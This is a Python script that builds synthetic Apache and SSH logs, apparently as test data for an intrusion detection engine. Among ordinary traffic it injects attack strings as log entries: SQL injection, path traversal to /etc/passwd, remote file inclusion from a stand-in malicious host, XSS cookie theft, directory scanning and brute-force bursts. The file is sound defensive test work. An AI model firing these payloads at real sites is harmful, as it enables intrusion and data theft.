import random
from datetime import datetime, timedelta

# List of normal User Agents and Referrers for variety
NORMAL_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1"
]
REFERRERS = [
    "https://www.google.com/",
    "https://github.com/",
    "https://stackoverflow.com/",
    "-"
]

# Normal/safe paths for Apache
NORMAL_PATHS = [
    ("/", "GET", 200, 4512),
    ("/about", "GET", 200, 3120),
    ("/contact", "GET", 200, 1890),
    ("/products", "GET", 200, 8950),
    ("/products?id=12", "GET", 200, 4210),
    ("/products?id=45", "GET", 200, 4180),
    ("/blog", "GET", 200, 5600),
    ("/blog/post-1", "GET", 200, 7120),
    ("/css/style.css", "GET", 200, 12500),
    ("/js/main.js", "GET", 200, 6800),
    ("/assets/logo.png", "GET", 200, 45200),
    ("/favicon.ico", "GET", 200, 1150)
]

def generate_apache_logs(num_lines=1000):
    """
    Generates realistic Apache combined logs.
    Includes clean traffic and injected attacks (DoS, Brute force, SQLi, LFI, XSS, Directory scanning).
    Timestamps are generated relative to the current time to ensure active detection.
    """
    now = datetime.now()
    log_entries = []
    
    # Pre-determined IPs
    clean_ips = [f"192.168.1.{random.randint(100, 200)}" for _ in range(10)] + \
                [f"203.0.113.{random.randint(10, 50)}" for _ in range(5)]
                
    attacker_dos = "85.25.43.11"
    attacker_sqli = "198.51.100.42"
    attacker_scan = "185.220.101.5"
    attacker_bf = "203.0.113.89"

    # Distribute the generation over the last 60 minutes
    for i in range(num_lines):
        time_offset = random.randint(0, 3600)  # within 1 hour
        entry_time = now - timedelta(seconds=time_offset)
        timestamp_str = entry_time.strftime("%d/%b/%Y:%H:%M:%S +0530")
        
        ip = random.choice(clean_ips)
        ua = random.choice(NORMAL_UAS)
        ref = random.choice(REFERRERS)
        
        # Decide if this entry is an attack vector (approx 10% rate of attack lines overall)
        rand_val = random.random()
        
        if rand_val < 0.85:
            # Clean requests
            path, method, status, size = random.choice(NORMAL_PATHS)
            # Add some 404s naturally (e.g. broken image links)
            if random.random() < 0.05:
                path = f"/assets/img-{random.randint(1,5)}.jpg"
                status = 404
                size = 280
            entry = f'{ip} - - [{timestamp_str}] "{method} {path} HTTP/1.1" {status} {size} "{ref}" "{ua}"'
            log_entries.append((entry_time, entry))
            
        elif rand_val < 0.88:
            # Injected Directory Scanning from attacker_scan (produces 404s/403s)
            scan_paths = [
                "/admin", "/admin/", "/admin/config.php", "/backup", "/backup.zip",
                "/.env", "/config.json", "/phpmyadmin", "/phpmyadmin/", "/wp-admin",
                "/secret.txt", "/db.sql", "/api/v1/debug", "/test", "/dev", "/license.txt"
            ]
            path = random.choice(scan_paths)
            status = random.choice([403, 404])
            entry = f'{attacker_scan} - - [{timestamp_str}] "GET {path} HTTP/1.1" {status} 290 "-" "Nikto Vulnerability Scanner"'
            log_entries.append((entry_time, entry))

        elif rand_val < 0.91:
            # Injected SQL Injection payloads from attacker_sqli
            sqli_payloads = [
                "/products.php?id=1%20UNION%20SELECT%20username,%20password%20FROM%20users",
                "/search.php?q=%27%20OR%201=1%20--",
                "/login.php?user=admin%27%20OR%20%271%27=%271",
                "/items?category=%27%20AND%20SLEEP(5)--",
                "/api/users/profile?id=%27%20UNION%20SELECT%20null,%20version()--"
            ]
            path = random.choice(sqli_payloads)
            status = random.choice([200, 500])
            entry = f'{attacker_sqli} - - [{timestamp_str}] "GET {path} HTTP/1.1" {status} 4120 "{ref}" "{ua}"'
            log_entries.append((entry_time, entry))

        elif rand_val < 0.93:
            # Injected Path Traversal and XSS payloads
            payloads = [
                "/download?file=../../../../etc/passwd",
                r"/view/static?path=..\..\..\windows\win.ini",
                "/index.php?page=http://malicious.com/shell.txt",
                "/comments/add?msg=<script>alert('XSS')</script>",
                "/search?q=<svg/onload=alert(1)>",
                "/profile?bio=javascript:alert(document.cookie)"
            ]
            path = random.choice(payloads)
            status = random.choice([400, 403, 404])
            entry = f'{attacker_sqli} - - [{timestamp_str}] "GET {path} HTTP/1.1" {status} 310 "{ref}" "{ua}"'
            log_entries.append((entry_time, entry))

        elif rand_val < 0.96:
            # Web Brute Force (POSTs to /login) from attacker_bf
            # Generate a sequence of POST requests to /login
            path = "/login"
            status = 401  # unauthorized
            entry = f'{attacker_bf} - - [{timestamp_str}] "POST {path} HTTP/1.1" {status} 1450 "http://example.com/login" "{ua}"'
            log_entries.append((entry_time, entry))
            
    # Inject a distinct, concentrated DoS spike (e.g., 90 requests in 5 seconds)
    # This guarantees the DoS engine alerts
    dos_start_time = now - timedelta(minutes=random.randint(10, 40))
    for i in range(85):
        # All within a 4-second span
        millisecond_offset = i * 40
        entry_time = dos_start_time + timedelta(milliseconds=millisecond_offset)
        timestamp_str = entry_time.strftime("%d/%b/%Y:%H:%M:%S +0530")
        entry = f'{attacker_dos} - - [{timestamp_str}] "GET / HTTP/1.1" 200 4512 "-" "{random.choice(NORMAL_UAS)}"'
        log_entries.append((entry_time, entry))

    # Sort everything chronologically before joining into a file string
    log_entries.sort(key=lambda x: x[0])
    return "\n".join([item[1] for item in log_entries])


def generate_ssh_logs(num_lines=300):
    """
    Generates realistic SSH authentication logs (/var/log/auth.log format).
    Includes successful connections, clean disconnects, and brute force login attempts.
    Timestamps are generated relative to the current time.
    """
    now = datetime.now()
    log_entries = []
    
    clean_ips = [f"192.168.1.{random.randint(10, 99)}" for _ in range(5)]
    attacker_ip = "45.227.254.10"
    
    normal_users = ["root", "webadmin", "ubuntu", "git", "deploy"]
    invalid_users = ["admin", "test", "user", "guest", "mysql", "oracle", "ftp", "temp"]

    # Generate log points over the last 1 hour
    for i in range(num_lines):
        time_offset = random.randint(0, 3600)
        entry_time = now - timedelta(seconds=time_offset)
        timestamp_str = entry_time.strftime("%b %d %H:%M:%S")
        
        # Decide event type
        rand_val = random.random()
        
        # 1. Clean successful SSH logins
        if rand_val < 0.30:
            ip = random.choice(clean_ips)
            user = random.choice(normal_users)
            pid = random.randint(5000, 15000)
            port = random.randint(49152, 65535)
            
            e1 = f"{timestamp_str} dev-server sshd[{pid}]: Accepted password for {user} from {ip} port {port} ssh2"
            e2 = f"{timestamp_str} dev-server sshd[{pid}]: pam_unix(sshd:session): session opened for user {user} by (uid=0)"
            log_entries.append((entry_time, e1))
            log_entries.append((entry_time + timedelta(milliseconds=100), e2))
            
            # Close session after some random duration
            session_duration = random.randint(10, 300)
            close_time = entry_time + timedelta(seconds=session_duration)
            close_timestamp = close_time.strftime("%b %d %H:%M:%S")
            e3 = f"{close_timestamp} dev-server sshd[{pid}]: pam_unix(sshd:session): session closed for user {user}"
            log_entries.append((close_time, e3))
            
        # 2. General non-auth sshd messages
        elif rand_val < 0.50:
            ip = random.choice(clean_ips)
            pid = random.randint(5000, 15000)
            e = f"{timestamp_str} dev-server sshd[{pid}]: Connection closed by authenticating user root {ip} port {random.randint(49000, 65000)} [preauth]"
            log_entries.append((entry_time, e))
            
        # 3. Natural single failed logins
        elif rand_val < 0.65:
            ip = random.choice(clean_ips)
            user = random.choice(normal_users)
            pid = random.randint(5000, 15000)
            port = random.randint(49000, 65000)
            e = f"{timestamp_str} dev-server sshd[{pid}]: Failed password for {user} from {ip} port {port} ssh2"
            log_entries.append((entry_time, e))
            
    # Injected concentration of failed logins from attacker_ip (SSH Brute Force)
    # Generate 12 failed attempts in quick succession (e.g. 1 failed login every 5-10 seconds)
    bf_start_time = now - timedelta(minutes=random.randint(15, 45))
    bf_pid = random.randint(20000, 25000)
    
    for i in range(12):
        sec_offset = i * random.randint(5, 12)
        entry_time = bf_start_time + timedelta(seconds=sec_offset)
        timestamp_str = entry_time.strftime("%b %d %H:%M:%S")
        port = random.randint(50000, 60000)
        
        # Mix invalid users and root attempts
        if i % 3 == 0:
            user = "root"
            msg = f"Failed password for {user} from {attacker_ip} port {port} ssh2"
        else:
            user = random.choice(invalid_users)
            msg = f"Failed password for invalid user {user} from {attacker_ip} port {port} ssh2"
            e_invalid = f"{timestamp_str} dev-server sshd[{bf_pid}]: Invalid user {user} from {attacker_ip} port {port}"
            log_entries.append((entry_time - timedelta(milliseconds=200), e_invalid))
            
        e_fail = f"{timestamp_str} dev-server sshd[{bf_pid}]: {msg}"
        log_entries.append((entry_time, e_fail))

    # Sort everything chronologically before return
    log_entries.sort(key=lambda x: x[0])
    return "\n".join([item[1] for item in log_entries])
